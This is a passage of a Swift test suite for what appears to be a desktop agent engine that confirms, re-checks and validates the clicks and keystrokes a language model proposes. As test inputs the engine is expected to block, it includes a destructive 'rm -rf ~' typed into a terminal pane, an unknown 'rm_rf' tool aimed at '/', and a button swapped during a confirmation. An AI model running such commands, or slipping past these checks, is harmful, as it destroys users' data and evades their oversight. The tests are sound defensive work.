        #expect(rig.desktop.inputs.count == 2, "moving in it and closing it are free")
    }

    // MARK: - What was judged is what is there

    @Test func aScreenThatChangedDuringTheQuestionIsLookedAtAgain() async {
        rig.show([button(1, "Send")] + fiveLinks.dropFirst())
        var name = "Send"
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: name) }
        rig.onQuestion = { [rig] confirm in
            name = "Delete account"
            rig.desktop.became[1] = HandsTarget(role: "AXButton", name: name)
            rig.engine.answer(confirm.id, approved: true)
        }
        await task([Tool.click(5, 5)])
        name = "Send"
        rig.desktop.became = [:]
        rig.llm.then(.calls(Tool.press(1)))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.questions == ["Click “Send” in TextEdit?", "Click “Send” in TextEdit?"] && rig.desktop.inputs.isEmpty, "clicked by pixel, and pressed from the list")
        #expect(history(2).contains("failed (the screen changed meanwhile; look again first)"))
    }

    @Test func aScreenThatChangedDuringTheQuickCheckIsLookedAtAgain() async {
        rig.show(fiveLinks)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Notes")
        rig.llm.duringCheck { [rig] in await MainActor.run { rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message to Ana") } }
        await task([Tool.key("Return")])
        #expect(rig.llm.quickChecks.count == 1 && rig.desktop.inputs.isEmpty, "the check spoke of another field")
        #expect(history(2).contains("failed (the screen changed meanwhile; look again first)"))
    }

    @Test func anElementIsJudgedByWhatItIsNow() async {
        rig.show([button(1, "Next"), button(2, "Skip")] + fiveLinks.dropFirst(2))
        rig.desktop.became = [1: HandsTarget(role: "AXButton", name: "Buy now"), 2: nil]
        await task([Tool.press(1)], [Tool.press(2)])
        #expect(rig.questions == ["Click “Buy now” in TextEdit?"] && rig.desktop.inputs.isEmpty)
        #expect(history(3).contains("failed (#2 is not there any more; look again first)"))
    }

    @Test func hePointsFirstAndJudgesWhatIsThereThen() async {
        rig.show(fiveLinks)
        var name = "Next"
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: name) }
        rig.desktop.whilePointing = { [rig] in
            name = "Buy now"   // a page can swap the button while the drop is on its way
            rig.desktop.became[3] = HandsTarget(role: "AXButton", name: name)
        }
        await task([Tool.click(5, 5)], [Tool.press(3)], [Tool.drag(1, 2, 9, 9)])
        #expect(rig.questions == ["Click “Buy now” in TextEdit?", "Click “Buy now” in TextEdit?", "Drag “Buy now” onto “Buy now” in TextEdit?"] && rig.desktop.inputs.isEmpty)
        #expect(rig.desktop.pointed == [CGPoint(x: 10, y: 10), CGPoint(x: 330, y: 50), CGPoint(x: 2, y: 4)], "and what he asks about is where the drop shows it")
    }

    // MARK: - The user comes first

    @Test func aSwitchWhileTheDropIsOnItsWayStopsThePress() async {
        rig.show(fiveLinks)
        let textEdit = rig.desktop.front
        rig.answers = [true, true]
        rig.desktop.whilePointing = { [rig] in rig.desktop.front = mail }
        await task([Tool.click(5, 5)])
        rig.desktop.front = textEdit
        await task([("scroll", ["x": 5, "y": 5, "direction": "down", "amount": 3, "modifiers": "", "say": ""])])
        #expect(rig.desktop.inputs.isEmpty)
        for request in [2, 4] { #expect(history(request).contains("failed (Mail is in front now, not TextEdit; look again first)"), "\(request)") }
    }

    /// Looking takes a second when an app hangs, and that is when people go elsewhere.
    @Test func aSwitchWhileHeLooksStopsThePressAndTheKeys() async {
        for action in [Tool.type("my private notes"), Tool.key("cmd+n"), Tool.click(5, 5)] {
            let rig = Rig()
            rig.show(fiveLinks)
            rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Body")
            rig.desktop.whileInspecting = { [rig] in rig.desktop.front = mail }
            rig.answers = [true]
            rig.llm.then(.calls(action))
            _ = await rig.engine.run(task: "do it")
            #expect(rig.desktop.inputs.isEmpty && rig.llm.text(2).contains("failed (Mail is in front now, not TextEdit; look again first)"), "\(action.0)")
        }
    }

    @Test func whateverHeSendsIsMeantForTheTasksApp() async {
        rig.show([field(1, "To")] + fiveLinks.dropFirst())
        await task([Tool.typeInto(1, "x"), Tool.press(2), Tool.click(5, 5), Tool.type("x"), Tool.key("Down")])
        #expect(rig.desktop.meant == Array(repeating: "TextEdit", count: 5))
    }

    @Test func nothingOfAReplyRunsOnceTheUserIsInAnotherApp() async {
        rig.desktop.running = [rig.desktop.front!, mail]
        rig.show(fiveLinks)
        rig.llm.before { [rig] n in await MainActor.run { if n == 1 { rig.desktop.front = mail } } }
        rig.answers = [true]
        let outcome = await task([Tool.ask("Send it?"), Tool.open("Safari"), Tool.type("hello")], [Tool.press(1)])
        #expect(rig.questions == ["You are in Mail now. Go back to TextEdit and carry on?"], "his own, and never the model's")
        #expect(rig.desktop.opened.isEmpty && rig.desktop.inputs == [.pressElement(1)])
        #expect(history(2).contains("1. Mail is in front now, not TextEdit, so nothing more of your reply ran: look again first\n"))
        #expect(rig.llm.images(2) == 1, "and it does look: with a fresh screenshot")
        #expect(rig.desktop.reads == ["TextEdit", "TextEdit", "TextEdit"] && outcome.app == "TextEdit", "Mail is the user's: the task does not move there")
    }

    @Test func anAppHeBroughtForwardHimselfIsFollowedButLookedAtFirst() async {
        rig.desktop.running = [rig.desktop.front!, mail]
        rig.show(fiveLinks)
        rig.show(fiveLinks, app: "Mail")
        // The link pressed in step 1 opens Mail, slowly: it arrives while the model thinks about step 2.
        rig.llm.before { [rig] n in await MainActor.run { if n == 2 { rig.desktop.front = mail } } }
        await task([Tool.press(1)], [Tool.type("hello")], [Tool.type("Dear Ana")])
        #expect(rig.desktop.inputs == [.pressElement(1), .type("Dear Ana")])
        #expect(rig.desktop.reads == ["TextEdit", "TextEdit", "Mail", "Mail"])
    }

    @Test func aSwitchInTheMiddleOfAReplyStopsTheRestOfIt() async {
        rig.show(fiveLinks)
        rig.llm.then(.calls(Tool.press(1), Tool.wait(30), Tool.type("hello")))
        async let running = rig.engine.run(task: "do it")
        await rig.eventually("waiting") { rig.clock.waits.contains(30) }
        rig.desktop.front = mail
        rig.clock.advance(by: 30)
        _ = await running
        #expect(rig.desktop.inputs == [.pressElement(1)])
    }

    /// The user works in Mail while he asks about TextEdit, and says yes from there: once is enough.
    @Test func aYesFromAnotherAppBringsHisOwnForward() async {
        rig.show([button(1, "Send")] + fiveLinks.dropFirst())
        rig.desktop.running = [rig.desktop.front!, mail]
        rig.onQuestion = { [rig] confirm in
            rig.desktop.front = mail
            rig.engine.answer(confirm.id, approved: true)
        }
        await task([Tool.press(1)])
        #expect(rig.questions == ["Click “Send” in TextEdit?"] && rig.desktop.inputs == [.pressElement(1)] && rig.desktop.front?.name == "TextEdit")

        // Where it does not come, nothing is pressed.
        let kept = Rig()
        kept.show([button(1, "Send")] + fiveLinks.dropFirst())
        kept.desktop.running = [kept.desktop.front!, mail]
        kept.onQuestion = { [kept] confirm in
            (kept.desktop.front, kept.desktop.slowToCome) = (mail, 1)
            kept.engine.answer(confirm.id, approved: true)
        }
        kept.llm.then(.calls(Tool.press(1)))
        _ = await kept.engine.run(task: "do it")
        #expect(kept.desktop.inputs.isEmpty && kept.llm.text(2).contains("failed (Mail is in front now, not TextEdit; look again first)"))
    }

    @Test func aSwitchDuringTheQuickCheckStopsWhatWasChecked() async {
        let checked = Rig()
        checked.show(fiveLinks)
        checked.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message")
        checked.llm.duringCheck { [checked] in await MainActor.run { checked.desktop.front = mail } }
        checked.llm.then(.calls(Tool.key("Return")))
        _ = await checked.engine.run(task: "do it")
        #expect(checked.desktop.inputs.isEmpty, "the quick check can take twenty seconds too")
    }

    /// Mallory's request comes in on top while the user reads the question about Ana's: another button, of the same name.
    @Test(arguments: ["Accept", "Continue"]) func theYesForOneButtonIsNoneForAnotherOfItsName(name: String) async {
        rig.show(fiveLinks)
        var rows = [1]
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: name, app: "TextEdit", element: rows[0]) }
        rig.onQuestion = { [rig] confirm in
            rows.insert(2, at: 0)
            rig.engine.answer(confirm.id, approved: true)
        }
        rig.llm.duringCheck { await MainActor.run { rows.insert(2, at: 0) } }
        await task([Tool.click(20, 20)])
        #expect(rig.desktop.inputs.isEmpty && history(2).contains("failed (the screen changed meanwhile; look again first)"))
    }

    /// A row of mail shows "Delete" at its end once the pointer is over it, and that is what the click would hit.
    @Test func whatShowsOnlyUnderThePointerIsSeenBeforeTheClick() async {
        rig.show(fiveLinks)
        rig.desktop.hit = { [rig] _ in rig.desktop.hovered.isEmpty ? HandsTarget(role: "AXStaticText", name: "12:30") : HandsTarget(role: "AXButton", name: "Delete") }
        await task([Tool.click(20, 20)])
        #expect(rig.questions == ["Click “Delete” in TextEdit?"] && rig.desktop.inputs.isEmpty)
        #expect(rig.desktop.hovered.first == CGPoint(x: 40, y: 40))
    }

    /// Tab moves the keyboard to a button, and the app says so a moment later. The Space after it is a click on that.
    @Test func theNextActionOfAReplyIsJudgedOnceTheLastOneShows() async {
        rig.show(fiveLinks)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Body", app: "TextEdit", value: "")
        var pauses = HandsPauses.none
        pauses.settle = 0.25
        var asked: [String] = []
        let engine = HandsEngine(llm: rig.llm, desktop: rig.desktop, mac: rig.mac, work: { _ in }, post: { if $0.confirm != nil, let text = $0.text { asked.append(text) } },
                                 clock: rig.clock, home: "/Users/me", pauses: pauses)
        rig.llm.then(.calls(Tool.key("Tab"), Tool.key("space")))
        async let running = engine.run(task: "do it")
        await rig.eventually("the first is done, and he waits") { rig.desktop.inputs.count == 1 && rig.clock.waits.contains { abs($0 - HandsLimits.glance) < 0.001 } }
        rig.desktop.focus = HandsTarget(role: "AXButton", name: "Delete account", app: "TextEdit")
        rig.clock.advance(by: HandsLimits.glance)
        await rig.eventually("asked") { !asked.isEmpty }
        engine.stop()
        _ = await running
        #expect(asked == ["Press Space on “Delete account” in TextEdit?"] && rig.desktop.inputs.count == 1)
    }

    /// What passes between two actions of one reply, in milliseconds: as little as it takes to see what the first one did.
    @Test func heWaitsForWhatShowsAndForNothingElse() async {
        let body = HandsTarget(role: "AXTextArea", name: "Body", app: "TextEdit", value: "")
        func passed(_ calls: (String, JSONValue)..., focus: HandsTarget? = nil, clicked: Bool = false, during: @escaping (Rig, HandsAction) -> Void = { _, _ in }) async -> Int {
            let clock = LeapingClock(), rig = Rig(clock: clock, pauses: HandsPauses())
            rig.show(fiveLinks)
            rig.desktop.focus = focus ?? body
            if clicked { rig.desktop.covered = [1: false] }
            rig.desktop.hit = { _ in HandsTarget(role: "AXLink", name: "Next page", app: "TextEdit") }
            rig.desktop.during = { during(rig, $0) }
            rig.answers = [true, true, true]
            rig.llm.then(.reply(.calls(calls)))
            _ = await rig.engine.run(task: "do it")
            #expect(rig.desktop.inputs.count == calls.count, "\(calls)")
            return clock.passed
        }
        let end = 250   // before the next look, whatever he did
        #expect(await passed(Tool.press(1), Tool.press(2), Tool.press(3)) == end, "nothing, between presses")
        #expect(await passed(Tool.type("one"), Tool.type(" two")) == end, "keys come in their order")
        #expect(await passed(Tool.key("cmd+a"), Tool.type("two")) == end, "and stay in the text")
        // The text stands there already, for the fake writes it down at once.
        #expect(await passed(Tool.type("cats"), Tool.key("Return")) == end)
        // A key that may move the keyboard: until it has moved, or a quarter of a second where that cannot be seen.
        #expect(await passed(Tool.key("Tab"), Tool.type("x"), during: { rig, _ in rig.desktop.focus?.name = "Subject" }) == end)
        #expect(await passed(Tool.key("Tab"), Tool.type("x")) == end + 255)
        #expect(await passed(Tool.press(1), Tool.type("x")) == end + 255)
        #expect(await passed(("scroll", ["x": 5, "y": 5, "direction": "down", "amount": 3, "modifiers": "", "say": ""]), Tool.press(1)) == end + 250, "what scrolls is still moving")
        // A pointer that has to go there first gives the row time to show its buttons.
        #expect(await passed(Tool.click(5, 5), Tool.click(50, 5)) == end + 200)
        // Where it is already, the first click must have got there: what it takes away would be judged, and the next one hit.
        #expect(await passed(Tool.click(5, 5), Tool.click(5, 5)) == end + 140)
        #expect(await passed(Tool.click(5, 5), Tool.press(1)) == end + 140)
        #expect(await passed(Tool.press(1), Tool.press(1), clicked: true) == end + 140, "a press that had to be a click is one")
    }

    /// How long the pointer rests before a click, in milliseconds: briefly over a control of the app's own that stays what it is,
    /// and in full where something may come up under it.
    @Test func thePointerRestsOnlyWhereSomethingMayComeUpUnderIt() async {
        func rests(_ role: String, element: Int? = 1, page: Bool = false, then other: String? = nil) async -> Int {
            let clock = LeapingClock(), rig = Rig(clock: clock, pauses: HandsPauses())
            rig.show(fiveLinks)
            rig.desktop.inPage = page
            rig.desktop.hit = { [rig] _ in
                HandsTarget(role: role, name: rig.desktop.hovered.isEmpty ? "Next" : other ?? "Next", app: "TextEdit", element: element)
            }
            rig.answers = [true]
            rig.llm.then(.calls(Tool.click(5, 5)))
            _ = await rig.engine.run(task: "do it")
            // Before the pointer goes there and after, and once more where he was made to wait: by a check, a question or another control.
            let waited = !rig.llm.quickChecks.isEmpty || !rig.questions.isEmpty, looks = 2 + (waited ? 1 : 0) + (other == nil ? 0 : 1)
            #expect(rig.desktop.inputs.count == 1 && rig.desktop.inspected.compactMap { $0 }.count == looks, "\(role)")
            return clock.passed - 250   // before the next look, whatever he did
        }
        for role in ["AXButton", "AXCheckBox"] { #expect(await rests(role) == 40, "\(role)") }
        #expect(await rests("AXButton", then: "Back") == 100, "it became another one")
        #expect(await rests("AXButton", page: true) == 100)
        #expect(await rests("AXButton", element: nil) == 100, "nobody can tell which one it is")
        for role in ["AXStaticText", "AXRow", "AXRadioButton", "AXMenuItem", "AXLink"] { #expect(await rests(role) == 100, "\(role)") }
    }

    /// A button that is read without its name is asked for it again, before the user is.
    @Test(arguments: [2, 100]) func aNameThatIsMissingIsAskedForAgain(times: Int) async {
        let rig = Rig(clock: LeapingClock(), pauses: HandsPauses())
        rig.show([button(1, "White")] + fiveLinks.dropFirst())
        rig.desktop.nameless = times
        rig.llm.then(.calls(Tool.press(1)))
        _ = await rig.engine.run(task: "do it")
        #expect((rig.questions.isEmpty && rig.llm.quickChecks.isEmpty) == (times == 2), "what stays nameless is never just pressed")
        if times == 2 { #expect(rig.desktop.inputs.count == 1) }
    }

    /// A text that nobody can read back: he gives it the whole quarter of a second before a Return sends it.
    @Test func aTextThatDoesNotShowIsGivenTime() async {
        let clock = LeapingClock(), rig = Rig(clock: clock, pauses: HandsPauses())
        rig.show(fiveLinks)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Body", app: "TextEdit")
        rig.llm.then(.calls(Tool.type("cats"), Tool.key("Return")))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.desktop.inputs.count == 2 && clock.passed == 505)
    }

    // MARK: - Text goes only where the keyboard really is

    @Test func typeIntoTypesNothingWhenTheKeyboardStaysWhereItWas() async {
        // The app answers that it moved the keyboard, and did not: a password field still has it.
        rig.show([field(1, "Email")] + fiveLinks.dropFirst())
        rig.desktop.movesFocus = false
        rig.desktop.focus = HandsTarget(role: "AXTextField", subrole: "AXSecureTextField")
        await task([Tool.typeInto(1, "ana@example.com")])
        #expect(rig.desktop.inputs.isEmpty && history(2).contains("failed (the keyboard did not move to #1: click it, then use type)"))

        // The same with the terminal pane of an editor, where the line break would run the text.
        let editor = Rig()
        editor.desktop.front = HandsApp(name: "Code", bundleID: "com.microsoft.VSCode", pid: 9)
        editor.show([field(1, "Search")] + fiveLinks.dropFirst(), app: "Code")
        editor.desktop.movesFocus = false
        editor.desktop.focus = HandsTarget(role: "AXTextArea", name: "shell", app: "Code", appID: "com.microsoft.VSCode")
        editor.answers = [true]
        editor.llm.then(.calls(Tool.typeInto(1, "rm -rf ~\n")))
        _ = await editor.engine.run(task: "do it")
        #expect(editor.desktop.inputs.isEmpty && editor.questions.count == 1, "a yes was for the search box")
    }

    @Test func typeIntoIsNotFooledByATwin() async {
        // Two boxes that say the same about themselves, and the keyboard stays in the first.
        rig.show([field(1, "Amount"), field(2, "Amount")] + fiveLinks.dropFirst(2))
        rig.desktop.movesFocus = false
        rig.desktop.focus = HandsTarget(role: "AXTextField", name: "Amount")
        rig.desktop.focused = 1
        await task([Tool.typeInto(2, "250")])
        #expect(rig.desktop.inputs.isEmpty && history(2).contains("failed (the keyboard did not move to #2: click it, then use type)"))
    }

    @Test func typeIntoTypesOnceTheFieldHasTheKeyboard() async {
        rig.show([field(1, "Email")] + fiveLinks.dropFirst())
        await task([Tool.typeInto(1, "ana@example.com")])
        #expect(rig.desktop.inputs == [.typeInto(element: 1, text: "ana@example.com")] && rig.desktop.focused == 1)
        #expect(history(2).contains("1. typed \"ana@example.com\" into textfield \"Email\"\n"), "by its name: the next list has other numbers")
        // An address bar shows the whole address only then: what stood there does not matter to text that sends nothing.
        rig.desktop.whileInspecting = { [rig] in rig.desktop.focus?.value = "https://example.com/all/of/it" }
        await task([Tool.typeInto(1, "weather")])
        #expect(rig.desktop.inputs.count == 2)
        // It has the keyboard, but a menu came up, and the letters would choose in that.
        rig.desktop.menu = HandsTarget(role: "AXMenuItem", app: "TextEdit")
        await task([Tool.typeInto(1, "weather")])
        #expect(rig.desktop.inputs.count == 2 && history(6).contains("click it, then use type"))
    }

    /// To add a line to a list he need not write the list anew.
    @Test func theTextGoesWhereItBelongs() async {
        rig.show([field(1, "List", value: "eggs")] + fiveLinks.dropFirst())
        for (place, now) in [("end", "eggs, milk"), ("start", ", milkeggs"), ("replace", ", milk")] {
            await task([Tool.typeInto(1, ", milk", place)])
            #expect(rig.desktop.focus?.value == now, "\(place)")
        }
    }

    // MARK: - Nothing the model returns is trusted

    @Test func whatTheModelReturnsIsValidatedBeforeAnythingRuns() async {
        rig.show(fiveLinks)
        await task([("rm_rf", ["path": "/"]), Tool.type("never")],
                   [Tool.click(5000, 20)],
                   [Tool.click(-1, 20)],
                   [Tool.type(String(repeating: "a", count: 4001))],
                   [("click", ["x": "ten", "y": 20, "button": "left", "count": 1, "modifiers": "", "say": ""])],
                   [("click", ["x": 10, "button": "left", "count": 1, "modifiers": "", "say": ""])],
                   [("click", ["x": 10, "y": 20, "button": "fist", "count": 1, "modifiers": "", "say": ""])],
                   [Tool.press(0)], [Tool.press(6)],
                   [Tool.key("hyper+q")], [Tool.key("cmd")],
                   [("type", "not an object")])
        #expect(rig.desktop.inputs.isEmpty && rig.desktop.opened.isEmpty)
        #expect(history(2).contains("1. an unknown tool {\"path\":\"/\"}: failed (I don't know how to rm_rf.)"))
        #expect(history(3).contains("failed (5000,20 is off the screen, which is 1000x576 pixels)"))
        #expect(history(5).contains("failed (text is too long (4001 characters; at most 4000 per action))"))
        #expect(history(6).contains("failed (x must be a number)"))
        #expect(history(7).contains("failed (y is missing)"))
        #expect(history(8).contains("failed (button must be one of: left, right, middle)"))
        #expect(history(9).contains("failed (no element #0 on screen now)"))
        #expect(history(11).contains("failed (unknown key hyper)"))
        #expect(history(12).contains("failed (no key in cmd)"))
        #expect(history(13).contains("failed (the arguments must be a JSON object)"))
    }

    @Test func numbersAreBroughtIntoRange() async {
        rig.show(fiveLinks)
        rig.llm.then(.calls(Tool.key("Down", times: 5000), Tool.key("Up", times: -3),
                            ("scroll", ["x": 5, "y": 5, "direction": "UP", "amount": 900, "modifiers": "alt", "say": ""]),
                            Tool.click(5, 5, count: 9), ("hold_key", ["keys": "space", "seconds": 9000, "say": ""]),
                            ("wait", ["seconds": 120, "say": ""])))
        rig.answers = [true, true]
        async let running = rig.engine.run(task: "numbers")
        await rig.eventually("waiting, half a minute at most") { rig.clock.waits.contains(30) }
        #expect(rig.questions == ["Click something without a name ×3 in TextEdit?", "Press Space for 300 s in TextEdit?"])
        #expect(rig.desktop.inputs == [.key(KeyCombo(key: "down"), repeats: 100), .key(KeyCombo(key: "up"), repeats: 1),
                                       .scroll(at: CGPoint(x: 10, y: 10), direction: .up, amount: 50, modifiers: .option),
                                       .click(at: CGPoint(x: 10, y: 10), button: .left, count: 3, modifiers: []),
                                       .holdKey(KeyCombo(key: "space"), seconds: 300)])
        rig.engine.stop()
        _ = await running
    }

    @Test func aFailedActionSkipsTheRestOfItsStepButNotTheTask() async {
        rig.show(fiveLinks)
        rig.desktop.refuse = { $0 == .pressElement(2) ? "that element can't be pressed" : nil }
        let outcome = await task([Tool.press(1), Tool.press(2), Tool.press(3)], [Tool.press(4)])
        #expect(rig.desktop.inputs == [.pressElement(1), .pressElement(4)])
        #expect(history(2).contains("1. pressed link \"Item 1\"\n1. press_element {\"element\":2} (link \"Item 2\"): failed (that element can't be pressed)\n\n"))
        #expect(rig.llm.images(2) == 1, "after a failure the next step gets a screenshot")
        #expect(outcome.state == .done && outcome.actions == ["Pressing “Item 1”", "Pressing “Item 4”"], "only what really happened is on the record")
    }
}
